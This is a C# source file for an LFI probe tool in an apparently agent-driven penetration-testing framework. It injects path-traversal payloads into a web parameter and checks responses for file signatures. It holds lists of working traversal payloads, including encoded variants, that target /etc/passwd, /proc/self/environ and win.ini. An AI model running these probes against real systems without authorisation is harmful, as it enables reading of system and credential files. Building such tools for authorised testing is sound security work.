using System.Net;
using System.Net.Http.Headers;
using System.Text;
using System.Text.Json;
using RTFMv2.Agents.Infrastructure;
using RTFMv2.Agents.Models;
using RTFMv2.Agents.Models.Enums;
using RTFMv2.Agents.Tools;

namespace RTFMv2.Agents.Implementations.Tools;

/// <summary>
/// Performs HTTP-based Local File Inclusion probing against a single target parameter template.
/// Uses OS-specific payload sets (Linux/Windows) and simple response-signature matching.
/// </summary>
public sealed class HttpLfiProbeTool : ToolBase
{
    private const string Placeholder = "INJECT_HERE";
    private const int DefaultPayloadLimit = 12;
    private const int DefaultTimeoutSeconds = 25;
    private const int DefaultMaxResponseBytes = 65536;
    private const int DefaultMaxRedirectHops = 2;

    public HttpLfiProbeTool(AuditLogger logger, ProcessRunner processRunner)
        : base(logger, processRunner) { }

    public override ToolMetadata Metadata => new(
        ToolId: "http-lfi-probe-tool",
        Name: "HTTP LFI Probe Tool",
        Category: "lfi-testing",
        Description: "Probes discovered parameters for Local File Inclusion using OS-specific payload lists.",
        SupportedPlatforms: ["Windows", "Linux"],
        Impact: ImpactLevel.ActiveLow,
        InputsSchema: new Dictionary<string, ParameterSchema>
        {
            ["url"] = new("string", "Target URL template. Should include INJECT_HERE placeholder.", true),
            ["parameterName"] = new("string", "Parameter under test.", true),
            ["httpMethod"] = new("string", "HTTP method (GET/POST/PUT/PATCH/DELETE).", false, "GET"),
            ["bodyTemplate"] = new("string", "Body template for non-GET methods; should include INJECT_HERE.", false),
            ["payloadListType"] = new("string", "Payload list selector: linux/windows/both.", false, "both"),
            ["headersText"] = new("string", "Optional raw headers to replay.", false),
            ["cookies"] = new("string", "Optional Cookie header value.", false),
            ["authHeader"] = new("string", "Optional Authorization header value.", false),
            ["payloadLimit"] = new("int", "Maximum payload attempts in this run.", false, DefaultPayloadLimit.ToString()),
            ["timeoutSeconds"] = new("int", "HTTP timeout per request.", false, DefaultTimeoutSeconds.ToString()),
            ["maxResponseBytes"] = new("int", "Max bytes to read from each response body.", false, DefaultMaxResponseBytes.ToString()),
            ["followRedirects"] = new("bool", "Follow same-origin redirects to inspect final response body.", false, "true"),
            ["maxRedirectHops"] = new("int", "Maximum same-origin redirects to follow when followRedirects=true.", false, DefaultMaxRedirectHops.ToString())
        },
        OutputsSchema: new Dictionary<string, string>
        {
            ["targetUrl"] = "Target URL template used for testing.",
            ["targetParameter"] = "Parameter tested.",
            ["httpMethod"] = "HTTP method used.",
            ["payloadListType"] = "Payload set used (linux/windows/both).",
            ["attemptCount"] = "Total payload attempts.",
            ["successfulAttempts"] = "Requests that executed successfully.",
            ["failedAttempts"] = "Requests that failed to execute.",
            ["findingCount"] = "Detected LFI signals.",
            ["findingsJson"] = "JSON array of LFI findings."
        },
        CommandTemplates:
        [
            new CommandTemplate(
                "default",
                "HTTP LFI probe",
                "In-process HTTP requests with OS-specific LFI payloads",
                "http-lfi-probe --url {url} --param {parameterName} --payloads {payloadListType}",
                new Dictionary<string, string>())
        ]);

    public override Task<ToolRunResult> DryRunAsync(ToolRunRequest request, CancellationToken cancellationToken = default)
    {
        var summary = "[DRY-RUN] Would execute HTTP LFI probes using Linux/Windows payload lists against the provided parameter target.";
        return Task.FromResult(new ToolRunResult(
            Metadata.ToolId,
            ToolRunStatus.Success,
            [EvidenceArtifact.FromInlineData(ArtifactType.RawLog, "Dry-run", summary)],
            summary,
            null,
            null,
            [],
            [],
            ["default"],
            DateTimeOffset.UtcNow,
            DateTimeOffset.UtcNow,
            request.CorrelationIds));
    }

    protected override async Task<ToolRunResult> ExecuteCoreAsync(
        ToolRunRequest request,
        AgentContext context,
        CorrelationIds ids,
        CancellationToken cancellationToken)
    {
        var startedAt = DateTimeOffset.UtcNow;

        if (!TryGetInput(request, "url", out var urlTemplate))
            return BuildFailure(ToolRunStatus.Failed, "Missing required input 'url'.", string.Empty, ids, startedAt);
        if (!TryGetInput(request, "parameterName", out var parameterName))
            return BuildFailure(ToolRunStatus.Failed, "Missing required input 'parameterName'.", string.Empty, ids, startedAt);

        var method = NormalizeHttpMethod(request.Inputs.GetValueOrDefault("httpMethod"));
        var bodyTemplate = request.Inputs.GetValueOrDefault("bodyTemplate");
        var payloadListType = NormalizePayloadListType(request.Inputs.GetValueOrDefault("payloadListType"));
        var payloadLimit = GetBoundedInt(request, "payloadLimit", DefaultPayloadLimit, 1, 250);
        var timeoutSeconds = GetBoundedInt(request, "timeoutSeconds", DefaultTimeoutSeconds, 5, 300);
        var maxResponseBytes = GetBoundedInt(request, "maxResponseBytes", DefaultMaxResponseBytes, 1024, 524288);
        var cookieHeader = NormalizeCookieHeader(request.Inputs.GetValueOrDefault("cookies"));
        var authHeader = NormalizeAuthorizationHeader(request.Inputs.GetValueOrDefault("authHeader"));
        var followRedirects = GetBooleanInput(request, "followRedirects", defaultValue: true);
        var maxRedirectHops = GetBoundedInt(request, "maxRedirectHops", DefaultMaxRedirectHops, 0, 10);

        var payloads = ResolvePayloads(payloadListType, payloadLimit);
        if (payloads.Count == 0)
        {
            return BuildFailure(
                ToolRunStatus.Failed,
                $"No payloads resolved for payloadListType='{payloadListType}'.",
                string.Empty,
                ids,
                startedAt);
        }

        var replayHeaders = ParseReplayHeaders(request.Inputs.GetValueOrDefault("headersText"));
        var attempts = new List<ProbeAttempt>(payloads.Count);
        var findings = new List<object>();

        var successCount = 0;
        var failureCount = 0;
        var redirectCount = 0;
        var authRedirectCount = 0;

        using var handler = new HttpClientHandler
        {
            AllowAutoRedirect = false,
            UseCookies = false
        };
        using var client = new HttpClient(handler)
        {
            Timeout = TimeSpan.FromSeconds(timeoutSeconds)
        };

        for (var i = 0; i < payloads.Count; i++)
        {
            cancellationToken.ThrowIfCancellationRequested();
            var payload = payloads[i];

            if (!TryBuildRequestTarget(urlTemplate, parameterName, payload.Value, out var requestUrl, out var targetError))
            {
                attempts.Add(new ProbeAttempt(
                    Index: i + 1,
                    Method: method,
                    RequestUrl: urlTemplate,
                    FinalUrl: urlTemplate,
                    RequestBody: string.Empty,
                    Payload: payload.Value,
                    PayloadOsFamily: payload.OsFamily,
                    Success: false,
                    InitialStatusCode: null,
                    FinalStatusCode: null,
                    RedirectLocation: string.Empty,
                    RedirectHops: 0,
                    AuthRedirectLikely: false,
                    RedirectChain: [],
                    Error: targetError,
                    MatchedIndicators: [],
                    ResponseSnippet: string.Empty));
                failureCount++;
                continue;
            }

            var requestBody = BuildRequestBody(method, bodyTemplate, parameterName, payload.Value);

            try
            {
                var probeResult = await SendWithOptionalRedirectFollowAsync(
                    client,
                    method,
                    requestUrl,
                    requestBody,
                    replayHeaders,
                    cookieHeader,
                    authHeader,
                    maxResponseBytes,
                    followRedirects,
                    maxRedirectHops,
                    cancellationToken).ConfigureAwait(false);

                var analysis = AnalyzeResponse(probeResult.ResponseBody, payload.OsFamily);
                if (analysis.IsFinding)
                {
                    findings.Add(new
                    {
                        EndpointUrl = requestUrl,
                        FinalUrl = probeResult.FinalUrl,
                        HttpMethod = method,
                        ParameterName = parameterName,
                        Payload = payload.Value,
                        PayloadOsFamily = payload.OsFamily,
                        HttpStatusCode = (int)probeResult.FinalStatusCode,
                        InitialHttpStatusCode = (int)probeResult.InitialStatusCode,
                        RedirectLocation = probeResult.RedirectLocation,
                        RedirectHops = probeResult.RedirectHops,
                        Indicator = analysis.Indicator,
                        MatchedIndicators = analysis.MatchedIndicators,
                        ResponseSnippet = Truncate(probeResult.ResponseBody, 600)
                    });
                }

                if (IsRedirectStatusCode(probeResult.InitialStatusCode))
                    redirectCount++;
                if (probeResult.AuthRedirectLikely)
                    authRedirectCount++;

                attempts.Add(new ProbeAttempt(
                    Index: i + 1,
                    Method: method,
                    RequestUrl: requestUrl,
                    FinalUrl: probeResult.FinalUrl,
                    RequestBody: requestBody ?? string.Empty,
                    Payload: payload.Value,
                    PayloadOsFamily: payload.OsFamily,
                    Success: true,
                    InitialStatusCode: probeResult.InitialStatusCode,
                    FinalStatusCode: probeResult.FinalStatusCode,
                    RedirectLocation: probeResult.RedirectLocation,
                    RedirectHops: probeResult.RedirectHops,
                    AuthRedirectLikely: probeResult.AuthRedirectLikely,
                    RedirectChain: probeResult.RedirectChain,
                    Error: string.Empty,
                    MatchedIndicators: analysis.MatchedIndicators,
                    ResponseSnippet: Truncate(probeResult.ResponseBody, 500)));
                successCount++;
            }
            catch (Exception ex)
            {
                attempts.Add(new ProbeAttempt(
                    Index: i + 1,
                    Method: method,
                    RequestUrl: requestUrl,
                    FinalUrl: requestUrl,
                    RequestBody: requestBody ?? string.Empty,
                    Payload: payload.Value,
                    PayloadOsFamily: payload.OsFamily,
                    Success: false,
                    InitialStatusCode: null,
                    FinalStatusCode: null,
                    RedirectLocation: string.Empty,
                    RedirectHops: 0,
                    AuthRedirectLikely: false,
                    RedirectChain: [],
                    Error: ex.Message,
                    MatchedIndicators: [],
                    ResponseSnippet: string.Empty));
                failureCount++;
            }
        }

        var findingsJson = findings.Count > 0 ? JsonSerializer.Serialize(findings) : "[]";
        var evidence = BuildAttemptEvidence(attempts, parameterName);
        evidence.Add(EvidenceArtifact.FromInlineData(ArtifactType.ParsedData, $"LFI findings: {parameterName}", findingsJson));

        var summary =
            $"LFI probing executed {attempts.Count} payload(s) for param '{parameterName}' " +
            $"(payloads={payloadListType}). Successful requests: {successCount}. Failed requests: {failureCount}. " +
            $"Redirect responses: {redirectCount}. Auth-redirect-likely: {authRedirectCount}. Findings: {findings.Count}.";

        var parsedData = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase)
        {
            ["targetUrl"] = urlTemplate,
            ["targetParameter"] = parameterName,
            ["httpMethod"] = method,
            ["payloadListType"] = payloadListType,
            ["attemptCount"] = attempts.Count.ToString(),
            ["successfulAttempts"] = successCount.ToString(),
            ["failedAttempts"] = failureCount.ToString(),
            ["redirectResponses"] = redirectCount.ToString(),
            ["authRedirectResponses"] = authRedirectCount.ToString(),
            ["followRedirects"] = followRedirects.ToString(),
            ["maxRedirectHops"] = maxRedirectHops.ToString(),
            ["findingCount"] = findings.Count.ToString(),
            ["findingsJson"] = findingsJson
        };

        if (successCount == 0)
        {
            return new ToolRunResult(
                Metadata.ToolId,
                ToolRunStatus.Failed,
                evidence,
                summary,
                parsedData,
                new ToolRunError(
                    "ExecutionError",
                    "All LFI probe requests failed to execute.",
                    "Target unreachable, invalid templates, or request construction errors."),
                [],
                [],
                [],
                startedAt,
                DateTimeOffset.UtcNow,
                ids);
        }

        var recommendations = new List<string>();
        if (findings.Count == 0)
            recommendations.Add("If no findings were detected, run with alternate payload set or deeper endpoint scope.");
        if (authRedirectCount > 0)
            recommendations.Add("Auth redirects detected. Verify cookie/auth replay and session validity before concluding no LFI.");

        if (authRedirectCount == successCount && successCount > 0 && findings.Count == 0)
        {
            return new ToolRunResult(
                Metadata.ToolId,
                ToolRunStatus.Partial,
                evidence,
                summary,
                parsedData,
                new ToolRunError(
                    "AuthRedirect",
                    "All successful probes redirected to an apparent authentication endpoint.",
                    "Session cookie missing, stale, or not accepted by target."),
                recommendations,
                [],
                [],
                startedAt,
                DateTimeOffset.UtcNow,
                ids);
        }

        if (failureCount > 0)
        {
            return new ToolRunResult(
                Metadata.ToolId,
                ToolRunStatus.Partial,
                evidence,
                summary,
                parsedData,
                null,
                recommendations,
                [],
                [],
                startedAt,
                DateTimeOffset.UtcNow,
                ids);
        }

        return BuildSuccess(evidence, summary, parsedData, [], recommendations, ids, startedAt);
    }

    protected override string GetCommandSummary(ToolRunRequest request)
    {
        var payloadSet = request.Inputs.GetValueOrDefault("payloadListType") ?? "both";
        var method = request.Inputs.GetValueOrDefault("httpMethod") ?? "GET";
        var parameter = request.Inputs.GetValueOrDefault("parameterName") ?? "?";
        return $"http-lfi-probe method={method} param={parameter} payloads={payloadSet}";
    }

    private static string NormalizeHttpMethod(string? rawMethod)
    {
        if (string.IsNullOrWhiteSpace(rawMethod))
            return "GET";

        var method = rawMethod.Trim().ToUpperInvariant();
        return method is "GET" or "POST" or "PUT" or "PATCH" or "DELETE" ? method : "GET";
    }

    private static string NormalizePayloadListType(string? raw)
    {
        if (string.IsNullOrWhiteSpace(raw))
            return "both";

        var normalized = raw.Trim().ToLowerInvariant();
        return normalized switch
        {
            "linux" => "linux",
            "windows" => "windows",
            "both" => "both",
            _ => "both"
        };
    }

    private static int GetBoundedInt(ToolRunRequest request, string key, int fallback, int min, int max)
    {
        if (!request.Inputs.TryGetValue(key, out var raw) || !int.TryParse(raw, out var value))
            return fallback;
        return Math.Clamp(value, min, max);
    }

    private static bool GetBooleanInput(ToolRunRequest request, string key, bool defaultValue)
    {
        if (!request.Inputs.TryGetValue(key, out var raw) || string.IsNullOrWhiteSpace(raw))
            return defaultValue;

        if (bool.TryParse(raw, out var parsedBool))
            return parsedBool;

        return raw.Trim() switch
        {
            "1" or "yes" or "y" or "on" => true,
            "0" or "no" or "n" or "off" => false,
            _ => defaultValue
        };
    }

    private static string NormalizeCookieHeader(string? rawCookieHeader)
    {
        if (string.IsNullOrWhiteSpace(rawCookieHeader))
            return string.Empty;

        var lines = rawCookieHeader
            .Split('\n', StringSplitOptions.RemoveEmptyEntries | StringSplitOptions.TrimEntries)
            .Where(l => !string.IsNullOrWhiteSpace(l))
            .ToArray();

        if (lines.Length == 0)
            return string.Empty;
        if (lines.Length == 1)
            return lines[0];

        return string.Join("; ", lines);
    }

    private static List<LfiPayload> ResolvePayloads(string payloadListType, int limit)
    {
        IEnumerable<LfiPayload> selected = payloadListType switch
        {
            "linux" => LinuxPayloads.Select(p => new LfiPayload(p, "linux")),
            "windows" => WindowsPayloads.Select(p => new LfiPayload(p, "windows")),
            _ => LinuxPayloads.Select(p => new LfiPayload(p, "linux"))
                .Concat(WindowsPayloads.Select(p => new LfiPayload(p, "windows")))
        };

        return selected
            .DistinctBy(p => $"{p.OsFamily}|{p.Value}", StringComparer.OrdinalIgnoreCase)
            .Take(limit)
            .ToList();
    }

    private static Dictionary<string, string> ParseReplayHeaders(string? headersText)
    {
        var headers = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
        if (string.IsNullOrWhiteSpace(headersText))
            return headers;

        foreach (var rawLine in headersText.Split('\n'))
        {
            var line = rawLine.Trim();
            if (line.Length == 0)
                continue;
            if (line.StartsWith("[", StringComparison.Ordinal))
                continue;
            if (line.StartsWith("HTTP/", StringComparison.OrdinalIgnoreCase))
                continue;
            if (line.Contains(' ') && !line.Contains(':'))
                continue;

            var separator = line.IndexOf(':');
            if (separator <= 0)
                continue;

            var name = line[..separator].Trim();
            var value = line[(separator + 1)..].Trim();
            if (name.Length == 0 || value.Length == 0)
                continue;
            if (!IsSafeReplayHeader(name))
                continue;

            headers[name] = value;
        }

        return headers;
    }

    private static string? ResolveContentType(IReadOnlyDictionary<string, string> headers)
    {
        return headers.TryGetValue("Content-Type", out var contentType) && !string.IsNullOrWhiteSpace(contentType)
            ? contentType
            : null;
    }

    private static void ApplyReplayHeaders(
        HttpRequestMessage request,
        IReadOnlyDictionary<string, string> headers,
        string cookieHeader,
        string authHeader,
        bool hasRequestBody)
    {
        foreach (var header in headers)
        {
            if (!IsSafeReplayHeader(header.Key))
            {
                continue;
            }
            if (!string.IsNullOrWhiteSpace(authHeader) &&
                header.Key.Equals("Authorization", StringComparison.OrdinalIgnoreCase))
            {
                continue;
            }

            request.Headers.TryAddWithoutValidation(header.Key, header.Value);
        }

        if (!string.IsNullOrWhiteSpace(cookieHeader))
            request.Headers.TryAddWithoutValidation("Cookie", cookieHeader);
        if (!string.IsNullOrWhiteSpace(authHeader))
            request.Headers.TryAddWithoutValidation("Authorization", authHeader);

        if (hasRequestBody && !request.Headers.Accept.Any())
            request.Headers.Accept.Add(new MediaTypeWithQualityHeaderValue("*/*"));
    }

    private static string NormalizeAuthorizationHeader(string? rawAuthorization)
    {
        if (string.IsNullOrWhiteSpace(rawAuthorization))
            return string.Empty;

        var trimmed = rawAuthorization.Trim();
        return trimmed.StartsWith("Authorization:", StringComparison.OrdinalIgnoreCase)
            ? trimmed["Authorization:".Length..].Trim()
            : trimmed;
    }

    private static bool IsSafeReplayHeader(string headerName)
    {
        if (string.IsNullOrWhiteSpace(headerName))
            return false;

        return headerName.Trim() switch
        {
            "User-Agent" => true,
            "Accept" => true,
            "Accept-Language" => true,
            "Accept-Encoding" => true,
            "Referer" => true,
            "Origin" => true,
            "Authorization" => true,
            "X-Requested-With" => true,
            "X-CSRF-Token" => true,
            "X-XSRF-TOKEN" => true,
            // Explicitly blocked response/protocol headers.
            "Host" => false,
            "Connection" => false,
            "Content-Length" => false,
            "Cookie" => false,
            "Set-Cookie" => false,
            "Content-Type" => false,
            "Transfer-Encoding" => false,
            "Server" => false,
            "Date" => false,
            "Location" => false,
            "Vary" => false,
            "Cache-Control" => false,
            "Expires" => false,
            "Last-Modified" => false,
            "ETag" => false,
            _ => false
        };
    }

    private static bool TryBuildRequestTarget(
        string urlTemplate,
        string parameterName,
        string payload,
        out string requestUrl,
        out string error)
    {
        requestUrl = string.Empty;
        error = string.Empty;

        if (string.IsNullOrWhiteSpace(urlTemplate))
        {
            error = "URL template is empty.";
            return false;
        }

        var rawCandidate = urlTemplate.Contains(Placeholder, StringComparison.Ordinal)
            ? urlTemplate.Replace(Placeholder, payload, StringComparison.Ordinal)
            : AppendParameter(urlTemplate, parameterName, payload);

        if (TryNormalizeAbsoluteUrl(rawCandidate, out requestUrl))
            return true;

        var encodedPayload = Uri.EscapeDataString(payload);
        var encodedCandidate = urlTemplate.Contains(Placeholder, StringComparison.Ordinal)
            ? urlTemplate.Replace(Placeholder, encodedPayload, StringComparison.Ordinal)
            : AppendParameter(urlTemplate, parameterName, encodedPayload);

        if (TryNormalizeAbsoluteUrl(encodedCandidate, out requestUrl))
            return true;

        error = "Could not construct a valid absolute request URL from target template and payload.";
        return false;
    }

    private static string AppendParameter(string urlTemplate, string parameterName, string payload)
    {
        if (!Uri.TryCreate(urlTemplate, UriKind.Absolute, out var uri))
            return urlTemplate;

        var builder = new UriBuilder(uri);
        var query = builder.Query;
        var raw = string.IsNullOrWhiteSpace(query)
            ? string.Empty
            : (query.StartsWith('?') ? query[1..] : query);
        var pair = $"{Uri.EscapeDataString(parameterName)}={payload}";
        builder.Query = string.IsNullOrWhiteSpace(raw) ? pair : $"{raw}&{pair}";
        return builder.Uri.AbsoluteUri;
    }

    private static bool TryNormalizeAbsoluteUrl(string candidate, out string normalized)
    {
        normalized = string.Empty;
        if (!Uri.TryCreate(candidate, UriKind.Absolute, out var uri))
            return false;

        var builder = new UriBuilder(uri)
        {
            Fragment = string.Empty
        };
        normalized = builder.Uri.AbsoluteUri;
        return true;
    }

    private static string? BuildRequestBody(string method, string? bodyTemplate, string parameterName, string payload)
    {
        if (method.Equals("GET", StringComparison.OrdinalIgnoreCase))
            return null;

        var encodedPayload = Uri.EscapeDataString(payload);
        if (!string.IsNullOrWhiteSpace(bodyTemplate))
        {
            if (bodyTemplate.Contains(Placeholder, StringComparison.Ordinal))
                return bodyTemplate.Replace(Placeholder, encodedPayload, StringComparison.Ordinal);

            return $"{bodyTemplate}&{Uri.EscapeDataString(parameterName)}={encodedPayload}";
        }

        return $"{Uri.EscapeDataString(parameterName)}={encodedPayload}";
    }

    private static async Task<ProbeHttpResult> SendWithOptionalRedirectFollowAsync(
        HttpClient client,
        string method,
        string requestUrl,
        string? requestBody,
        IReadOnlyDictionary<string, string> replayHeaders,
        string cookieHeader,
        string authHeader,
        int maxResponseBytes,
        bool followRedirects,
        int maxRedirectHops,
        CancellationToken cancellationToken)
    {
        if (!Uri.TryCreate(requestUrl, UriKind.Absolute, out var originalUri))
            throw new InvalidOperationException($"Invalid request URL: {requestUrl}");

        var redirectChain = new List<string>();
        var currentUri = originalUri;
        var currentMethod = method;
        string? currentBody = requestBody;

        HttpResponseMessage? response = null;
        try
        {
            response = await SendRequestAsync(client, currentUri, currentMethod, currentBody, replayHeaders, cookieHeader, authHeader, cancellationToken)
                .ConfigureAwait(false);

            var initialStatusCode = response.StatusCode;
            var initialLocation = ResolveRedirectLocation(response, currentUri);
            var redirectHops = 0;
            var redirectLocation = initialLocation?.AbsoluteUri ?? string.Empty;

            while (IsRedirectStatusCode(response.StatusCode) && followRedirects && redirectHops < maxRedirectHops)
            {
                var nextLocation = ResolveRedirectLocation(response, currentUri);
                if (nextLocation is null)
                    break;
                if (!IsSameOrigin(originalUri, nextLocation))
                    break;

                redirectChain.Add(nextLocation.AbsoluteUri);
                redirectHops++;

                response.Dispose();
                currentUri = nextLocation;
                currentMethod = "GET";
                currentBody = null;
                response = await SendRequestAsync(client, currentUri, currentMethod, currentBody, replayHeaders, cookieHeader, authHeader, cancellationToken)
                    .ConfigureAwait(false);
            }

            var responseBody = await ReadResponseBodySafeAsync(response, maxResponseBytes, cancellationToken).ConfigureAwait(false);
            var authRedirectLikely = IsAuthRedirectLikely(initialLocation, redirectChain, currentUri, responseBody);

            return new ProbeHttpResult(
                InitialStatusCode: initialStatusCode,
                FinalStatusCode: response.StatusCode,
                FinalUrl: currentUri.AbsoluteUri,
                RedirectLocation: redirectLocation,
                RedirectHops: redirectHops,
                AuthRedirectLikely: authRedirectLikely,
                ResponseBody: responseBody,
                RedirectChain: redirectChain);
        }
        finally
        {
            response?.Dispose();
        }
    }

    private static async Task<HttpResponseMessage> SendRequestAsync(
        HttpClient client,
        Uri requestUri,
        string method,
        string? requestBody,
        IReadOnlyDictionary<string, string> replayHeaders,
        string cookieHeader,
        string authHeader,
        CancellationToken cancellationToken)
    {
        var httpMethod = new HttpMethod(method);
        using var request = new HttpRequestMessage(httpMethod, requestUri);
        ApplyReplayHeaders(request, replayHeaders, cookieHeader, authHeader, !string.IsNullOrWhiteSpace(requestBody));

        if (!string.IsNullOrWhiteSpace(requestBody))
        {
            var contentType = ResolveContentType(replayHeaders) ?? "application/x-www-form-urlencoded";
            request.Content = new StringContent(requestBody, Encoding.UTF8);
            if (MediaTypeHeaderValue.TryParse(contentType, out var mediaType))
                request.Content.Headers.ContentType = mediaType;
            else
                request.Content.Headers.ContentType = new MediaTypeHeaderValue("application/x-www-form-urlencoded");
        }

        return await client.SendAsync(request, HttpCompletionOption.ResponseHeadersRead, cancellationToken).ConfigureAwait(false);
    }

    private static Uri? ResolveRedirectLocation(HttpResponseMessage response, Uri requestUri)
    {
        var location = response.Headers.Location;
        if (location is null)
            return null;
        if (location.IsAbsoluteUri)
            return location;
        return Uri.TryCreate(requestUri, location, out var combined) ? combined : null;
    }

    private static bool IsSameOrigin(Uri original, Uri candidate)
    {
        return string.Equals(original.Scheme, candidate.Scheme, StringComparison.OrdinalIgnoreCase) &&
               string.Equals(original.Host, candidate.Host, StringComparison.OrdinalIgnoreCase) &&
               original.Port == candidate.Port;
    }

    private static bool IsRedirectStatusCode(HttpStatusCode statusCode) =>
        statusCode is HttpStatusCode.Moved or
            HttpStatusCode.Redirect or
            HttpStatusCode.RedirectMethod or
            HttpStatusCode.RedirectKeepVerb or
            HttpStatusCode.TemporaryRedirect or
            HttpStatusCode.PermanentRedirect;

    private static bool IsAuthRedirectLikely(
        Uri? initialLocation,
        IReadOnlyList<string> redirectChain,
        Uri finalUri,
        string responseBody)
    {
        if (ContainsAuthPath(initialLocation?.AbsoluteUri))
            return true;

        foreach (var redirect in redirectChain)
        {
            if (ContainsAuthPath(redirect))
                return true;
        }

        if (ContainsAuthPath(finalUri.AbsoluteUri))
            return true;

        if (string.IsNullOrWhiteSpace(responseBody))
            return false;

        var body = responseBody.ToLowerInvariant();
        return (body.Contains("login", StringComparison.Ordinal) || body.Contains("sign in", StringComparison.Ordinal)) &&
               (body.Contains("password", StringComparison.Ordinal) || body.Contains("username", StringComparison.Ordinal));
    }

    private static bool ContainsAuthPath(string? url)
    {
        if (string.IsNullOrWhiteSpace(url))
            return false;

        var normalized = url.ToLowerInvariant();
        return normalized.Contains("/login", StringComparison.Ordinal) ||
               normalized.Contains("signin", StringComparison.Ordinal) ||
               normalized.Contains("auth", StringComparison.Ordinal) ||
               normalized.Contains("logout", StringComparison.Ordinal);
    }

    private static async Task<string> ReadResponseBodySafeAsync(
        HttpResponseMessage response,
        int maxBytes,
        CancellationToken cancellationToken)
    {
        try
        {
            var bytes = await response.Content.ReadAsByteArrayAsync(cancellationToken).ConfigureAwait(false);
            if (bytes.Length == 0)
                return string.Empty;

            var toRead = Math.Min(maxBytes, bytes.Length);
            return Encoding.UTF8.GetString(bytes, 0, toRead);
        }
        catch
        {
            return string.Empty;
        }
    }

    private static LfiAnalysis AnalyzeResponse(string responseBody, string payloadOsFamily)
    {
        if (string.IsNullOrWhiteSpace(responseBody))
            return LfiAnalysis.NoMatch;

        var normalized = responseBody.ToLowerInvariant();
        var indicators = payloadOsFamily.Equals("windows", StringComparison.OrdinalIgnoreCase)
            ? WindowsResponseIndicators
            : LinuxResponseIndicators;

        var matched = indicators
            .Where(i => normalized.Contains(i.Token, StringComparison.Ordinal))
            .Select(i => i.Label)
            .Distinct(StringComparer.OrdinalIgnoreCase)
            .ToList();

        if (matched.Count == 0)
            return LfiAnalysis.NoMatch;

        var strongMatch = payloadOsFamily.Equals("windows", StringComparison.OrdinalIgnoreCase)
            ? matched.Any(m => m.Contains("win.ini", StringComparison.OrdinalIgnoreCase) ||
                               m.Contains("16-bit", StringComparison.OrdinalIgnoreCase))
            : matched.Any(m => m.Contains("passwd", StringComparison.OrdinalIgnoreCase));

        if (!strongMatch && matched.Count < 2)
            return LfiAnalysis.NoMatch;

        var indicator = payloadOsFamily.Equals("windows", StringComparison.OrdinalIgnoreCase)
            ? "Windows file signature detected"
            : "Linux file signature detected";

        return new LfiAnalysis(true, indicator, matched);
    }

    private static List<EvidenceArtifact> BuildAttemptEvidence(IReadOnlyList<ProbeAttempt> attempts, string parameterName)
    {
        var evidence = new List<EvidenceArtifact>(attempts.Count);
        foreach (var attempt in attempts)
        {
            var sb = new StringBuilder();
            sb.AppendLine($"ATTEMPT: {attempt.Index}");
            sb.AppendLine($"METHOD: {attempt.Method}");
            sb.AppendLine($"URL: {attempt.RequestUrl}");
            if (!string.Equals(attempt.RequestUrl, attempt.FinalUrl, StringComparison.OrdinalIgnoreCase))
                sb.AppendLine($"FINAL_URL: {attempt.FinalUrl}");
            sb.AppendLine($"PARAM: {parameterName}");
            sb.AppendLine($"PAYLOAD_OS: {attempt.PayloadOsFamily}");
            sb.AppendLine($"PAYLOAD: {attempt.Payload}");
            if (!string.IsNullOrWhiteSpace(attempt.RequestBody))
            {
                sb.AppendLine("--- REQUEST BODY ---");
                sb.AppendLine(attempt.RequestBody);
            }

            sb.AppendLine($"RESULT: {(attempt.Success ? "Success" : "Failed")}");
            if (attempt.InitialStatusCode is not null)
                sb.AppendLine($"STATUS_INITIAL: {(int)attempt.InitialStatusCode.Value} {attempt.InitialStatusCode.Value}");
            if (attempt.FinalStatusCode is not null)
                sb.AppendLine($"STATUS_FINAL: {(int)attempt.FinalStatusCode.Value} {attempt.FinalStatusCode.Value}");
            if (!string.IsNullOrWhiteSpace(attempt.RedirectLocation))
                sb.AppendLine($"REDIRECT_LOCATION: {attempt.RedirectLocation}");
            if (attempt.RedirectHops > 0)
                sb.AppendLine($"REDIRECT_HOPS: {attempt.RedirectHops}");
            if (attempt.RedirectChain.Count > 0)
                sb.AppendLine($"REDIRECT_CHAIN: {string.Join(" -> ", attempt.RedirectChain)}");
            if (attempt.AuthRedirectLikely)
                sb.AppendLine("AUTH_REDIRECT_LIKELY: true");
            if (!string.IsNullOrWhiteSpace(attempt.Error))
                sb.AppendLine($"ERROR: {attempt.Error}");
            if (attempt.MatchedIndicators.Count > 0)
                sb.AppendLine($"INDICATORS: {string.Join(", ", attempt.MatchedIndicators)}");
            if (!string.IsNullOrWhiteSpace(attempt.ResponseSnippet))
            {
                sb.AppendLine("--- RESPONSE SNIPPET ---");
                sb.AppendLine(attempt.ResponseSnippet);
            }

            evidence.Add(EvidenceArtifact.FromInlineData(
                ArtifactType.Command,
                $"lfi probe attempt {attempt.Index}: {attempt.Method} {attempt.RequestUrl}",
                sb.ToString().TrimEnd()));
        }

        return evidence;
    }

    private static string Truncate(string value, int maxLength)
    {
        if (string.IsNullOrEmpty(value) || value.Length <= maxLength)
            return value;
        return value[..maxLength] + "...";
    }

    private static readonly string[] LinuxPayloads =
    [
        "../../../../../../etc/passwd",
        "../../../../../etc/passwd",
        "../../../../etc/passwd",
        "../../../etc/passwd",
        "../../etc/passwd",
        "../etc/passwd",
        "/etc/passwd",
        "../../../../../../etc/hosts",
        "../../../../../etc/hosts",
        "../../../../etc/hosts",
        "../../../../../../proc/self/environ",
        "../../../../../proc/self/environ"
    ];

    private static readonly string[] WindowsPayloads =
    [
        @"..\..\..\..\windows\win.ini",
        @"..\..\..\windows\win.ini",
        @"..\..\windows\win.ini",
        @"..\windows\win.ini",
        @"C:\Windows\win.ini",
        @"..\..\..\..\windows\system32\drivers\etc\hosts",
        @"C:\Windows\System32\drivers\etc\hosts",
        "..%5c..%5c..%5c..%5cwindows%5cwin.ini",
        "..%5c..%5c..%5c..%5cwindows%5csystem32%5cdrivers%5cetc%5chosts",
        "..%255c..%255c..%255c..%255cwindows%255cwin.ini",
        "..%255c..%255c..%255c..%255cwindows%255csystem32%255cdrivers%255cetc%255chosts",
        @"C:/Windows/win.ini"
    ];

    private static readonly IndicatorToken[] LinuxResponseIndicators =
    [
        new("root:x:0:0", "passwd:root entry"),
        new("daemon:x:", "passwd:daemon entry"),
        new("nobody:x:", "passwd:nobody entry"),
        new("/bin/bash", "passwd:shell marker"),
        new("/usr/sbin/nologin", "passwd:nologin marker")
    ];

    private static readonly IndicatorToken[] WindowsResponseIndicators =
    [
        new("[extensions]", "win.ini:[extensions]"),
        new("[fonts]", "win.ini:[fonts]"),
